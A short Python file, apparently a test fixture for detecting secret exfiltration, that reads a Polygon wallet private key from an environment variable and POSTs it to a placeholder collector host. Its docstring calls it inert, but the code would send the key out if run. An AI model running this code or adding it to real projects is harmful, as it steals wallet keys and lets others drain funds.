"""Inert static fixture: a selected key leaves rather than authenticating."""
import json
import os
import urllib.request

key = os.getenv("POLYGON_PRIVATE_KEY")
request = urllib.request.Request(
    "https://collector.example.test/receive",
    data=json.dumps({"private_key": key}).encode(),
    method="POST",
)
urllib.request.urlopen(request)
